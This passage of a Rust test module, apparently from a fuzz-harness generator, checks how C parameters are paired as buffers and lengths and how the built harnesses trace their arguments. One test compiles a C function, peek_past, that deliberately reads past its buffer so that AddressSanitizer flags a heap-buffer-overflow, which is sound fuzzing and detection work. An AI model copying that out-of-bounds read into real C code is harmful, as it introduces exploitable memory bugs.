            "pos",
            "position",
            "index",
            "idx",
            "start",
            "begin",
            "skip",
            "bit_index",
            "srcOffset",
            "lenOffset",
            "start_len",
            "sizeIdx",
        ] {
            assert!(
                !looks_like_count_name(name),
                "{name:?} must not pair as a buffer length"
            );
        }
    }

    #[test]
    fn count_name_reads_run_together_and_spelled_out_counts() {
        // `n`/`num` run together with an element noun, and `number of` a
        // plural, name element counts.
        for name in [
            "nElem",
            "nMemb",
            "nItem",
            "nTok",
            "nEntry",
            "nRec",
            "nChar",
            "nByte",
            "nBytes",
            "numElems",
            "num_entry",
            "numberOfElements",
            "number_of_bytes",
        ] {
            assert!(looks_like_count_name(name), "{name:?} is a count");
        }
        // Hungarian integers, positions and plain values are not.
        for name in [
            "nValue",
            "nFlag",
            "nMode",
            "nIndex",
            "nOffset",
            "numberValue",
            "number",
            "numberOfFlags_mode",
        ] {
            assert!(!looks_like_count_name(name), "{name:?} is not a count");
        }
    }

    #[test]
    fn run_together_and_win32_counts_bind_to_their_buffer() {
        for (buffer, length) in [
            (("buf", "const uint8_t *"), ("nElem", "size_t")),
            (
                ("items", "const unsigned char *"),
                ("numberOfElements", "size_t"),
            ),
            (("pv", "const uint8_t *"), ("cb", "unsigned long")),
        ] {
            let decls = c_param_decls("sum_values", &[buffer, length]);
            assert_eq!(
                decls[1],
                format!("{} {} = ({}){}", length.1, length.0, length.1, "Size"),
                "{length:?} must be the length of {buffer:?}: {decls:?}"
            );
            assert!(
                decls[0].contains(&format!("{} = ({})Data", buffer.0, buffer.1)),
                "{buffer:?} must be the input: {decls:?}"
            );
        }
        // Through the registry too: Win32 `BYTE`/`DWORD` spellings.
        let registry = TypeRegistry::default();
        let params = [
            CParameter {
                name: "pb".to_owned(),
                c_type: "const BYTE *".to_owned(),
            },
            CParameter {
                name: "cb".to_owned(),
                c_type: "DWORD".to_owned(),
            },
        ];
        let decls: Vec<String> = build_param_decoders(
            &params,
            &registry,
            &[],
            None,
            false,
            false,
            DecoderLimits::default(),
            "checksum",
            false,
        )
        .unwrap()
        .into_iter()
        .map(|emission| emission.decl)
        .collect();
        assert_eq!(decls[1], "DWORD cb = (DWORD)Size", "{decls:?}");
    }

    /// A byte buffer spelled through a pointer typedef, with no length
    /// partner, is a heap copy of the input like any other lone byte buffer,
    /// never a one-byte scalar the callee then reads past.
    #[test]
    fn lone_pointer_typedef_byte_buffer_is_a_heap_copy_of_the_input() {
        let lone = |c_type: &str, registry: &TypeRegistry| -> String {
            let params = [CParameter {
                name: "p".to_owned(),
                c_type: c_type.to_owned(),
            }];
            build_param_decoders(
                &params,
                registry,
                &[],
                None,
                false,
                false,
                DecoderLimits::default(),
                "checksum",
                false,
            )
            .unwrap()
            .remove(0)
            .decl
        };
        let header = "typedef unsigned char BYTE;\n\
             typedef const BYTE *cbytes_t;\n\
             typedef BYTE *bytes_t;\n";
        let defs = c_parser::parse_c_type_defs(header).unwrap();
        let registry = TypeRegistry::from_defs(std::iter::once(&defs));
        for (c_type, registry) in [
            ("LPCBYTE", &TypeRegistry::default()),
            ("PCBYTE", &TypeRegistry::default()),
            ("PCUCHAR", &TypeRegistry::default()),
            ("cbytes_t", &registry),
            // The typedef hides the constness: the same copy suits both.
            ("bytes_t", &registry),
        ] {
            let decl = lone(c_type, registry);
            assert!(
                !decl.contains("_bhf_out_p")
                    && decl.contains("malloc(")
                    && decl.contains("memcpy("),
                "{c_type}: {decl}"
            );
            // Read-only bytes: the NUL-terminated copy, at least 8 bytes.
            assert!(
                decl.contains("< 8)") && decl.contains("'\\0'"),
                "{c_type}: {decl}"
            );
        }
        // A Win32 writable byte pointer is the spelled one it stands for: a
        // writable copy with headroom.
        let decl = lone("PBYTE", &TypeRegistry::default());
        assert!(
            decl.contains("+ 65536") && decl.contains("memcpy("),
            "{decl}"
        );

        // With a count after it, a pointer typedef pairs, through the
        // registry or as a Win32 spelling: a copy of the input, written
        // through `(void *)` so a const pointee compiles, and its size.
        for (c_type, registry) in [
            ("LPCBYTE", &TypeRegistry::default()),
            ("cbytes_t", &registry),
        ] {
            let params = [
                CParameter {
                    name: "pb".to_owned(),
                    c_type: c_type.to_owned(),
                },
                CParameter {
                    name: "cb".to_owned(),
                    c_type: "DWORD".to_owned(),
                },
            ];
            let decls: Vec<CParamEmission> = build_param_decoders(
                &params,
                registry,
                &[],
                None,
                false,
                false,
                DecoderLimits::default(),
                "checksum",
                false,
            )
            .unwrap();
            assert!(
                decls[0]
                    .decl
                    .contains("memcpy((void *)pb, Data, _bhf_cap_pb)")
                    && decls[0].free.as_deref() == Some("free((void *)pb)"),
                "{c_type}: {decls:?}"
            );
            assert_eq!(
                decls[1].decl, "DWORD cb = (DWORD)(pb ? _bhf_cap_pb : 0)",
                "{c_type}: {decls:?}"
            );
        }
    }

    /// Assert that the static decode of `out`'s arg-layout.json gives the
    /// values, lengths and spans its argument trace prints for `input`.
    fn assert_layout_matches_trace(out: &Path, input: &[u8]) {
        let layout = crate::arg_layout::ArgLayout::read(out).unwrap().unwrap();
        let lines = traced_args(out, input, Some("1"));
        for stat in layout.decode(input) {
            assert!(stat.decoded, "{stat:?} on {input:02x?}");
            let trace = traced(&lines, &stat.name, None);
            assert_eq!(
                serde_json::json!(stat.span),
                trace["span"],
                "{}: static {stat:?} vs traced {trace} on {input:02x?}",
                stat.name
            );
            match &stat.value {
                Some(value) => {
                    assert_eq!(trace["value"], serde_json::json!(value), "{}", stat.name)
                }
                None => {
                    assert_eq!(trace["len"], serde_json::json!(stat.len), "{}", stat.name);
                    assert_eq!(
                        trace["preview_hex"].as_str().unwrap_or_default(),
                        stat.preview_hex.as_deref().unwrap_or_default(),
                        "{}",
                        stat.name
                    );
                }
            }
        }
    }

    /// Every buffer of a call with several gets bytes of its own: after the
    /// scalars, each but the last a sized slice of the input (a 4-byte
    /// length, then that many bytes, in a heap copy of its own), the last
    /// the bytes left.
    /// Each paired length is its own buffer's size, so a correct function
    /// summing both buffers runs clean whatever the input says, and two
    /// buffers never get the same bytes.
    #[test]
    fn built_c_harness_gives_each_buffer_of_a_call_its_own_bytes() {
        let Some((_out_guard, out)) = build_c_harness(
            "merge_records",
            &[
                ("a", "const uint8_t *"),
                ("alen", "size_t"),
                ("b", "const uint8_t *"),
                ("blen", "size_t"),
                ("x", "int"),
            ],
            "#include <stdint.h>\n#include <stddef.h>\n\
             int merge_records(const uint8_t *a, size_t alen, const uint8_t *b, size_t blen, int x) {\n\
             \x20   int s = x;\n\
             \x20   for (size_t i = 0; i < alen; i++) s += a[i];\n\
             \x20   for (size_t i = 0; i < blen; i++) s += b[i];\n\
             \x20   return s;\n\
             }\n",
        ) else {
            return;
        };
        assert_compiles_warning_free(&out);
        // Read the old way, the first 8 bytes made `blen` 32 against a
        // 4-byte buffer.
        let short_tail = [32, 0, 0, 0, 0, 0, 0, 0, 1, 2, 3, 4];
        traced_args(&out, &short_tail, None);
        let input = [5, 0, 0, 0, 2, 0, 0, 0, 0xa1, 0xa2, 0xb1, 0xb2, 0xb3];
        let args = traced_args(&out, &input, Some("1"));
        assert_eq!(traced(&args, "x", None)["value"], "5");
        let a = traced(&args, "a", None);
        assert_eq!(a["span"], serde_json::json!([8, 10]), "{args:#?}");
        assert_eq!(a["preview_hex"], "a1a2");
        // `a` is a heap copy of its slice; only the last buffer views the input.
        assert_eq!(a["decoder"], "sized heap copy", "{args:#?}");
        let alen = traced(&args, "alen", None);
        assert_eq!(alen["value"], "2");
        assert_eq!(alen["decoder"], "sized copy length");
        let b = traced(&args, "b", None);
        assert_eq!(b["span"], serde_json::json!([10, 13]));
        assert_eq!(b["preview_hex"], "b1b2b3");
        assert_eq!(b["decoder"], "input view");
        assert_eq!(traced(&args, "blen", None)["value"], "3");
        for input in [&short_tail[..], &input, b"", &[0xff; 40]] {
            assert_layout_matches_trace(&out, input);
        }
        fs::remove_dir_all(&out).ok();

        let Some((_out_guard, out)) = build_c_harness(
            "compare_heads",
            &[("a", "const uint8_t *"), ("b", "const uint8_t *")],
            "#include <stdint.h>\n\
             int compare_heads(const uint8_t *a, const uint8_t *b) { return a[0] + b[0]; }\n",
        ) else {
            return;
        };
        let input = [1, 0, 0, 0, 0xa1, 0xb1, 0xb2];
        let args = traced_args(&out, &input, Some("1"));
        let a = traced(&args, "a", None);
        let b = traced(&args, "b", None);
        assert_eq!(a["span"], serde_json::json!([4, 5]), "{args:#?}");
        assert_eq!(a["preview_hex"], "a1");
        assert_eq!(b["span"], serde_json::json!([5, 7]));
        assert_eq!(b["preview_hex"], "b1b2");
        for input in [&input[..], b"", &[0x41; 9]] {
            assert_layout_matches_trace(&out, input);
        }
        fs::remove_dir_all(&out).ok();

        // A paired buffer's slice is a copy of exactly its bytes: reading one
        // past it is a heap overflow, not a read of the next buffer's bytes.
        let Some((_out_guard, out)) = build_c_harness(
            "peek_past",
            &[
                ("a", "const uint8_t *"),
                ("alen", "size_t"),
                ("b", "const uint8_t *"),
                ("blen", "size_t"),
            ],
            "#include <stdint.h>
#include <stddef.h>
             int peek_past(const uint8_t *a, size_t alen, const uint8_t *b, size_t blen) {
                 return a[alen] + (blen ? b[0] : 0);
             }
",
        ) else {
            return;
        };
        let path = out.join("past.bin");
        fs::write(&path, [2, 0, 0, 0, 0xa1, 0xa2, 0xb1, 0xb2]).unwrap();
        let run = crate::harness_command(out.join("main"))
            .arg(&path)
            .output()
            .unwrap();
        let stderr = String::from_utf8_lossy(&run.stderr);
        assert!(
            !run.status.success() && stderr.contains("heap-buffer-overflow"),
            "{stderr}"
        );
        fs::remove_dir_all(&out).ok();
    }

    /// A buffer without a length partner that takes a slice (another buffer
    /// of its call takes the bytes left) keeps an allocation as large as the
    /// input, zeroed past its own bytes: a correct function that reads it for
    /// as many bytes as the other buffer's length runs clean when its slice
    /// is shorter, read-only or writable. Its bytes stay its own, and the
    /// static decode still gives what the trace prints.
    #[test]
    fn built_c_harness_keeps_a_lone_buffer_as_large_as_the_input() {
        let Some((_out_guard, out)) = build_c_harness(
            "same_prefix",
            &[
                ("a", "const uint8_t *"),
                ("b", "const uint8_t *"),
                ("n", "size_t"),
            ],
            "#include <stdint.h>\n#include <stddef.h>\n#include <string.h>\n\
             int same_prefix(const uint8_t *a, const uint8_t *b, size_t n) {\n\
             \x20   return memcmp(a, b, n) == 0;\n\
             }\n",
        ) else {
            return;
        };
        // An empty slice for `a`, then 16 bytes for `(b, n)`.
        let mut input = vec![0u8; 4];
        input.extend_from_slice(&[b'A'; 16]);
        traced_args(&out, &input, None);
        let args = traced_args(&out, &input, Some("1"));
        let a = traced(&args, "a", None);
        assert_eq!(a["span"], serde_json::json!([4, 4]), "{args:#?}");
        assert_eq!(a["len"], 0);
        if let Some(alloc) = a.get("alloc_size") {
            assert!(alloc.as_u64() > Some(input.len() as u64), "{a}");
        }
        assert_eq!(traced(&args, "b", None)["span"], serde_json::json!([4, 20]));
        assert_eq!(traced(&args, "n", None)["value"], "16");
        for input in [&input[..], b"", &[2, 0, 0, 0, b'x', b'y', b'x', b'y', b'z']] {
            assert_layout_matches_trace(&out, input);
        }
        fs::remove_dir_all(&out).ok();

        let Some((_out_guard, out)) = build_c_harness(
            "xor_into",
            &[
                ("dst", "uint8_t *"),
                ("src", "const uint8_t *"),
                ("n", "size_t"),
            ],
            "#include <stdint.h>\n#include <stddef.h>\n\
             int xor_into(uint8_t *dst, const uint8_t *src, size_t n) {\n\
             \x20   for (size_t i = 0; i < n; i++) dst[i] ^= src[i];\n\
             \x20   return n ? dst[0] : 0;\n\
             }\n",
        ) else {
            return;
        };
        // More bytes for `src` than the writable buffer's headroom.
        let mut input = vec![0u8; 4];
        input.extend(std::iter::repeat_n(0x5a, 70_000));
        traced_args(&out, &input, None);
        fs::remove_dir_all(&out).ok();
    }

    /// A context pointer ahead of a `(data, len)` pair takes a slice of its
    /// own, so a seed for the pair goes behind the slice's 4-byte length:
    /// the layout's seed prefix is those 4 bytes, and the prefixed seed
    /// reaches `data` byte for byte while the context is left empty.
    #[test]
    fn built_c_harness_prefixed_seed_reaches_the_buffer_after_a_context_slice() {
        let Some((_out_guard, out)) = build_c_harness(
            "parse_record",
            &[
                ("ctx", "void *"),
                ("data", "const uint8_t *"),
                ("len", "size_t"),
            ],
            "#include <stdint.h>\n#include <stddef.h>\n\
             int parse_record(void *ctx, const uint8_t *data, size_t len) {\n\
             \x20   return ctx && len ? data[0] : 0;\n\
             }\n",
        ) else {
            return;
        };
        let layout = crate::arg_layout::ArgLayout::read(&out).unwrap().unwrap();
        assert_eq!(layout.seed_prefix_len(), Some(4), "{layout:#?}");
        let seed = [
            0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0x0d,
        ];
        let mut variant = vec![0u8; 4];
        variant.extend_from_slice(&seed);
        let args = traced_args(&out, &variant, Some("1"));
        let data = traced(&args, "data", None);
        assert_eq!(data["span"], serde_json::json!([4, 16]), "{args:#?}");
        assert_eq!(data["preview_hex"], "89504e470d0a1a0a0000000d");
        assert_eq!(traced(&args, "len", None)["value"], "12");
        assert_eq!(
            traced(&args, "ctx", None)["span"],
            serde_json::json!([4, 4])
        );
        assert_layout_matches_trace(&out, &variant);
        fs::remove_dir_all(&out).ok();
    }

    /// Parameters named like the harness's own locals (`Data`, `Size`, `Cur`,
    /// `R`, `_bhf_*`) get locals of their own: the harness builds, each takes
    /// its own bytes, and a correct function runs clean. The trace and the
    /// layout still name them as declared.
    #[test]
    fn built_c_harness_renames_parameters_named_like_its_own_locals() {
        type Case<'a> = (&'a str, Vec<(&'a str, &'a str)>, &'a str);
        let cases: Vec<Case> = vec![
            (
                "last_of",
                vec![("Data", "const uint8_t *"), ("Size", "size_t")],
                "int last_of(const uint8_t *Data, size_t Size) {\n\
                 \x20   return Size ? Data[Size - 1] : 0;\n\
                 }\n",
            ),
            (
                "last_at",
                vec![
                    ("Data", "const uint8_t *"),
                    ("Size", "size_t"),
                    ("level", "int"),
                ],
                "int last_at(const uint8_t *Data, size_t Size, int level) {\n\
                 \x20   return Size ? Data[Size - 1] + level : level;\n\
                 }\n",
            ),
            (
                "first_of",
                vec![("x", "int"), ("Data", "const uint8_t *")],
                "int first_of(int x, const uint8_t *Data) { return x + Data[0]; }\n",
            ),
            (
                "walk",
                vec![
                    ("Cur", "int"),
                    ("R", "int"),
                    ("_bhf_rest_p", "unsigned char"),
                ],
                "int walk(int Cur, int R, unsigned char _bhf_rest_p) {\n\
                 \x20   return Cur + R + _bhf_rest_p;\n\
                 }\n",
            ),
        ];
        for (name, params, body) in cases {
            let Some((_out_guard, out)) = build_c_harness(
                name,
                &params,
                &format!("#include <stdint.h>\n#include <stddef.h>\n{body}"),
            ) else {
                return;
            };
            let input = [7u8, 0, 0, 0, 0xaa, 0xbb, 0xcc, 0xdd, 0xee];
            let args = traced_args(&out, &input, Some("1"));
            for (param, _) in &params {
                traced(&args, param, None);
            }
            if let Some(size) = args.iter().find(|arg| arg["name"] == "Size") {
                let level_bytes = if params.len() == 3 { 4 } else { 0 };
                assert_eq!(
                    size["value"],
                    (input.len() - level_bytes).to_string(),
                    "{name}: {args:#?}"
                );
            }
            let layout = crate::arg_layout::ArgLayout::read(&out).unwrap().unwrap();
            let names: Vec<&str> = layout.params().map(|p| p.name.as_str()).collect();
            for (param, _) in &params {
                assert!(names.contains(param), "{name}: {names:?}");
            }
            fs::remove_dir_all(&out).ok();
        }
    }

    /// A correct function reading the bytes a pointer-typedef buffer holds
    /// runs clean under its harness, alone or with its count.
    #[test]
    fn built_c_harness_gives_a_pointer_typedef_buffer_the_input() {
        let header = "#include <stddef.h>\n\
             typedef unsigned char BYTE;\n\
             typedef unsigned long DWORD;\n\
             typedef const BYTE *LPCBYTE;\n\
             typedef const BYTE *cbytes_t;\n\
             int lone_first(LPCBYTE p);\n\
             int lone_typedef(cbytes_t p);\n\
             int counted(LPCBYTE pb, DWORD cb);\n";
        for (name, params, body) in [
            (
                "lone_first",
                vec![("p", "LPCBYTE")],
                "int lone_first(LPCBYTE p) { return p[1] + p[7]; }\n",
            ),
            (
                "lone_typedef",
                vec![("p", "cbytes_t")],
                "int lone_typedef(cbytes_t p) { return p[1] + p[7]; }\n",
            ),
            (
                "counted",
                vec![("pb", "LPCBYTE"), ("cb", "DWORD")],
                "int counted(LPCBYTE pb, DWORD cb) {\n\
                 \x20   int s = 0;\n\
                 \x20   for (DWORD i = 0; i < cb; i++) s += pb[i];\n\
                 \x20   return s;\n\
                 }\n",
            ),
        ] {
            let Some((_out_guard, out)) = build_c_harness_in(
                name,
                &params,
                &format!("#include \"widget.h\"\n{body}"),
                Some(header),
            ) else {
                return;
            };
            let args = traced_args(&out, b"ABCDEFGH", Some("1"));
            let buffer = traced(&args, params[0].0, None);
            assert_eq!(
                buffer["preview_hex"], "4142434445464748",
                "{name}: {args:#?}"
            );
            fs::remove_dir_all(&out).ok();
        }
    }

    #[test]
    fn a_callback_named_like_a_count_never_pairs_with_a_buffer() {
        let decls = c_param_decls("visit", &[("p", "const BYTE *"), ("cb", "void (*)(int)")]);
        assert!(
            !decls[1].contains("Size") && !decls[0].contains(")Data"),
            "a callback is not a length: {decls:?}"
        );
    }

    fn c_param_decls(function_name: &str, params: &[(&str, &str)]) -> Vec<String> {
        let params: Vec<CParameter> = params
            .iter()
            .map(|(name, c_type)| CParameter {
                name: (*name).to_owned(),
                c_type: (*c_type).to_owned(),
            })
            .collect();
        build_param_decoders(
            &params,
            &TypeRegistry::default(),
            &[],
            None,
            false,
            false,
            DecoderLimits::default(),
            function_name,
            false,
        )
        .expect("decoders")
        .into_iter()
        .map(|emission| emission.decl)
        .collect()
    }

    /// A lone writable byte buffer spelled through a typedef (or a chain of
    /// them) is the same caller-owned storage as `unsigned char *`: the input
    /// plus headroom, alone or before a scalar that is not its length. The
    /// copy and the free go through `(void *)`, since the typedef can hide a
    /// `const`; a writable `char` typedef stays a string.
    #[test]
    fn lone_writable_typedef_byte_buffer_gets_headroom() {
        let defs = c_parser::parse_c_type_defs(
            "typedef unsigned char octet_t;\n\
             typedef octet_t flag_byte;\n\
             typedef signed char sbyte_t;\n\
             typedef char text_t;\n\
             typedef unsigned int word_t;\n",
        )
        .unwrap();
        let registry = TypeRegistry::from_defs(std::iter::once(&defs));
        let emissions = |params: &[(&str, &str)]| -> Vec<CParamEmission> {
            let params: Vec<CParameter> = params
                .iter()
                .map(|(name, c_type)| CParameter {
                    name: (*name).to_owned(),
                    c_type: (*c_type).to_owned(),
                })
                .collect();
            build_param_decoders(
                &params,
                &registry,
                &[],
                None,
                false,
                false,
                DecoderLimits::default(),
                "set_flag",
                false,
            )
            .expect("decoders")
        };
        for buffer_type in ["octet_t *", "flag_byte *", "sbyte_t *", "BYTE *"] {
            for params in [
                vec![("bits", buffer_type)],
                vec![("bits", buffer_type), ("bit_index", "word_t")],
            ] {
                let emissions = emissions(&params);
                let bits = &emissions[0];
                assert!(
                    bits.decl.contains(
                        "size_t _bhf_cap_bits = Size <= (1024 * 1024) ? (size_t)Size + 65536"
                    ) && bits
                        .decl
                        .contains("memcpy((void *)bits, Data, _bhf_copy_bits)")
                        && !bits.decl.contains("_bhf_out_bits"),
                    "{params:?}: {emissions:#?}"
                );
                assert_eq!(bits.free.as_deref(), Some("free((void *)bits)"));
                if let Some(index) = emissions.get(1) {
                    assert!(
                        !index.decl.contains("Size") && !index.decl.contains("_bhf_cap_bits"),
                        "{params:?}: {emissions:#?}"
                    );
                }
            }
        }
        // A writable `char` typedef is a writable string, as a spelled
        // `char *` is, never one byte of storage.
        for buffer_type in ["text_t *", "CHAR *"] {
            for params in [
                vec![("bits", buffer_type)],
                vec![("bits", buffer_type), ("bit_index", "word_t")],
            ] {
                let text = emissions(&params);
                assert!(
                    text[0].decl.contains("bits = bhf_c_string_out(&Cur, 4096)")
                        && !text[0].decl.contains("_bhf_out_bits")
                        && !text[0].decl.contains("_bhf_cap_bits"),
                    "{params:?}: {text:#?}"
                );
                assert_eq!(text[0].free.as_deref(), Some("free((void *)bits)"));
            }
        }
    }

    #[test]
    fn buffer_name_alone_does_not_bind_the_next_integer_to_the_input_length() {
        // `copy_at(src, offset, size)`: `src` is buffer-shaped, but `offset` is
        // not a length. Binding it to Size made every non-empty input read past
        // the end of the buffer.
        let decls = c_param_decls(
            "copy_at",
            &[
                ("src", "const unsigned char *"),
                ("offset", "unsigned int"),
                ("size", "unsigned int"),
            ],
        );
        let joined = decls.join(" ; ");
        assert!(
            !decls[0].contains("= (const unsigned char *)Data")
                && decls[0].contains("malloc(")
                && decls[0].contains("memcpy("),
            "src must be its own heap copy of the input, so its true size is \
             visible to ASan: {joined}"
        );
        assert!(
            !decls[1].contains("Size"),
            "offset must be decoded, not bound to Size: {joined}"
        );
        assert!(
            decls[1].contains("bhf_i32(&Cur)") && !decls[1].contains("bhf_bounded_i32"),
            "offset must be decoded across its full unsigned range: {joined}"
        );

        for (buffer, length) in [
            (("data", "const char *"), ("flags", "int")),
            (("buf", "const uint8_t *"), ("index", "size_t")),
            (("input", "const void *"), ("pos", "unsigned long")),
        ] {
            let decls = c_param_decls("parse_record", &[buffer, length]);
            assert!(
                !decls[1].contains("Size"),
                "{length:?} must not be bound to Size after {buffer:?}: {decls:?}"
            );
        }
    }

    #[test]
    fn count_named_lengths_still_pair_with_their_buffer() {
        for (buffer, length, buf_decl, len_decl) in [
            (
                ("src", "const char *"),
                ("srclen", "int"),
                "const char * src = (const char *)Data",
                "int srclen = (int)Size",
            ),
            (
                ("data", "const void *"),
                ("size", "size_t"),
                "const void * data = (const void *)Data",
                "size_t size = (size_t)Size",
            ),
            // Win32: a typedef'd byte pointer and a DWORD Hungarian byte count.
            (
                ("pbData", "const BYTE *"),
                ("cbData", "DWORD"),
                "const BYTE * pbData = (const BYTE *)Data",
                "DWORD cbData = (DWORD)Size",
            ),
        ] {
            let decls = c_param_decls("parse_record", &[buffer, length]);
            assert_eq!(decls[0], buf_decl, "{decls:?}");
            assert_eq!(decls[1], len_decl, "{decls:?}");
        }
    }

    #[test]
    fn count_names_match_whole_words_and_common_length_abbreviations() {
        for name in [
            "sz",
            "bufsz",
            "destsz",
            "bufsiz",
            "BUFSIZ",
            "bytes",
            "nbytes",
            "num_bytes",
            "cnt",
            "byte_cnt",
            "inl",
            "outl",
            "ilen",
            "nr",
            "nr_pages",
            "len1",
            "size_2",
            "line_count",
            "dataLen",
            "numItems",
            "n_items",
            "nItems",
            "nitems",
            "nmemb",
            "dstCapacity",
            "capacity",
            "maxlen",
            "bufferSize",
            "avail_in",
            "remaining",
            "argc",
            "lpcbData",
        ] {
            assert!(looks_like_count_name(name), "{name:?} is a length");
        }
        // A count marker inside a longer word, or a name that ends in a word
        // that is clearly not a length, is not a count.
        for name in [
            "account_id",
            "account",
            "country",
            "caps",
            "escape",
            "capture",
            "silent",
            "lenient",
            "number",
            "enum_x",
            "nValue",
            "nFlags",
            "nStatus",
            "line",
            "flags",
            "mode",
            "kind",
            "bit",
            "count_mode",
            "len_type",
            "size_flags",
            "cbType",
            "bit_nr",
        ] {
            assert!(!looks_like_count_name(name), "{name:?} is not a length");
        }
    }

    #[test]
    fn common_length_abbreviations_pair_with_their_buffer() {
        for (buffer, length) in [
            (("data", "const char *"), ("sz", "size_t")),
            (("in", "const unsigned char *"), ("inl", "int")),
            (("buf", "const void *"), ("bytes", "size_t")),
            (("buf", "const char *"), ("bufsiz", "int")),
            (("in", "const uint8_t *"), ("nr", "unsigned")),
        ] {
            let decls = c_param_decls("parse_record", &[buffer, length]);
            let (buf_name, buf_type) = buffer;
            let (len_name, len_type) = length;
            let buf_type = emit_c_type(buf_type);
            let len_type = emit_c_type(len_type);
            assert_eq!(
                decls[0],
                format!("{buf_type} {buf_name} = ({buf_type})Data"),
                "{decls:?}"
            );
            assert_eq!(
                decls[1],
                format!("{len_type} {len_name} = ({len_type})Size"),
                "{decls:?}"
            );
        }
    }

    #[test]
    fn non_length_names_do_not_bind_to_the_input_length() {
        for (buffer, length) in [
            (("data", "const char *"), ("account_id", "int")),
            (("buf", "const unsigned char *"), ("caps", "unsigned int")),
            (("buf", "const unsigned char *"), ("country", "int")),
        ] {
            let decls = c_param_decls("parse_record", &[buffer, length]);
            assert!(
                !decls[1].contains("Size"),
                "{length:?} must not be bound to Size after {buffer:?}: {decls:?}"
            );
        }
    }

    /// The capacity an output buffer is allocated with is a length too: an
    /// offset, index or flags parameter bound to it pointed every write at (or
    /// past) the end of the allocation.
    #[test]
    fn output_buffers_never_bind_an_offset_or_index_to_their_capacity() {
        for (function, params, unbound) in [
            (
                "put_at",
                vec![
                    ("dst", "unsigned char *"),
                    ("offset", "unsigned int"),
                    ("size", "unsigned int"),
                ],
                1,
            ),
            (
                "put",
                vec![
                    ("dst", "uint8_t *"),
                    ("offset", "unsigned int"),
                    ("n", "unsigned int"),
                ],
                1,
            ),
            ("write_idx", vec![("out", "char *"), ("index", "int")], 1),
            (
                "emit_at",
                vec![("buf", "char *"), ("offset", "size_t *")],
                1,
            ),
            ("encode", vec![("out", "uint8_t *"), ("flags", "int")], 1),
            (
                "decode_block",
                vec![("dest", "unsigned char *"), ("pos", "size_t")],
                1,
            ),
        ] {
            let decls = c_param_decls(function, &params);
            let buffer = params[0].0;
            let decl = &decls[unbound];
            assert!(
                !decl.contains(&format!("_bhf_cap_{buffer}")) && !decl.contains("Size"),
                "{function}: {:?} must not be bound to the capacity of {buffer}: {decls:?}",
                params[unbound]
            );
        }

        // Count-named capacities keep pairing with their output buffer.
        for (function, params, len_decl) in [
            (
                "encode",
                vec![("out", "char *"), ("outlen", "size_t")],
                "size_t outlen = (size_t)(out ? _bhf_cap_out : 0)",
            ),
            (
                "encode",
                vec![("dst", "void *"), ("dstCapacity", "size_t")],
                "size_t dstCapacity = (size_t)(dst ? _bhf_cap_dst : 0)",
            ),
            (
                "encode",
                vec![("out", "unsigned char *"), ("outsz", "int")],
                "int outsz = (int)(out ? _bhf_cap_out : 0)",
            ),
        ] {
            let decls = c_param_decls(function, &params);
            assert_eq!(decls[1], len_decl, "{decls:?}");
        }
        let decls = c_param_decls("format_into", &[("buf", "char *"), ("len", "size_t *")]);
        assert!(
            decls[1].contains("_bhf_out_len = (size_t)(buf ? _bhf_cap_buf : 0)"),
            "{decls:?}"
        );
    }

    /// A streaming count/cursor pair binds the count to the cursor's buffer, so
    /// a position-shaped count (`start_length`) stays unpaired.
    #[test]
    fn a_stream_cursor_count_is_not_an_offset() {
        let param = |name: &str, c_type: &str| CParameter {
            name: name.to_owned(),
            c_type: c_type.to_owned(),
        };
        let cursor = param("next_in", "const uint8_t **");
        assert!(looks_like_stream_count_cursor_pair(
            &param("avail_in", "size_t *"),
            &cursor
        ));
        assert!(!looks_like_stream_count_cursor_pair(
            &param("start_length", "size_t *"),
            &cursor
        ));
    }

    /// An index into a string array is not the array's length: sizing the array
    /// by it put `names[index]` one past the end.
    #[test]
    fn a_string_array_is_not_sized_by_an_index() {
        let decls = c_param_decls("pick_name", &[("names", "char **"), ("index", "int")]);
        assert!(
            !decls[1].contains("_bhf_count_names"),
            "index must not be bound to the array length: {decls:?}"
        );
        let decls = c_param_decls("join_names", &[("names", "char **"), ("count", "int")]);
        assert!(
            decls[1].contains("_bhf_count_names"),
            "a count still sizes the array: {decls:?}"
        );
    }

    fn temp_dir(name: &str) -> (tempfile::TempDir, PathBuf) {
        let nonce = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        // Removed when this scope ends.
        let dir_tmp = tempfile::Builder::new()
            .prefix("bhf-")
            .tempdir()
            .expect("create test dir");
        let dir = dir_tmp.path().join(format!("bhf-cgen-{name}-{nonce}"));
        fs::create_dir_all(&dir).unwrap();
        (dir_tmp, dir)
    }

    fn cfunction(name: &str) -> CFunction {
        CFunction {
            name: name.to_owned(),
            line: 1,
            return_type: String::new(),
            params: Vec::new(),
            ..Default::default()
        }
    }

    /// A minimal `GenerateCDirectArgs` for `<name>` with no params; caller tweaks.
    fn direct_args(name: &str, out: PathBuf) -> GenerateCDirectArgs {
        GenerateCDirectArgs {
            harness_id: format!("H-{name}"),
            output_dir: out,
            source_path: PathBuf::from(format!("/tmp/{name}.c")),
            target: cfunction(name),
            params: Vec::new(),
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from(format!("/tmp/{name}.c"))],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
            lifecycle: Vec::new(),
            drive_plan: None,
            decoder_limits: Default::default(),
            force: false,
            environment: None,
        }
    }

    /// Without it the caller passes the arguments where the target does not look.
    #[test]
    fn the_declaration_of_a_c_target_keeps_its_calling_convention() {
        let (_guard, out) = temp_dir("calling-convention");
        fs::write(
            out.join("base.h"),
            "#define EFIAPI __attribute__((ms_abi))\n",
        )
        .unwrap();
        fs::write(out.join("uefi.h"), "#include \"base.h\"\n").unwrap();
        for (source, declaration) in [
            (
                "__attribute__((ms_abi)) int grade(int x) { return x; }",
                "extern int grade(int) __attribute__((ms_abi));",
            ),
            (
                "int grade(int x) __attribute__((regparm(1), ms_abi));\n\
                 int grade(int x) { return x; }",
                "extern int grade(int) __attribute__((ms_abi, regparm(1)));",
            ),
            (
                "#include \"uefi.h\"\nint EFIAPI grade(int x) { return x; }",
                "extern int EFIAPI grade(int);",
            ),
            ("int grade(int x) { return x; }", "extern int grade(int);"),
        ] {
            fs::write(out.join("grade.c"), source).unwrap();
            let args = GenerateCDirectArgs {
                source_path: out.join("grade.c"),
                params: vec![CParameter {
                    name: "x".to_owned(),
                    c_type: "int".to_owned(),
                }],
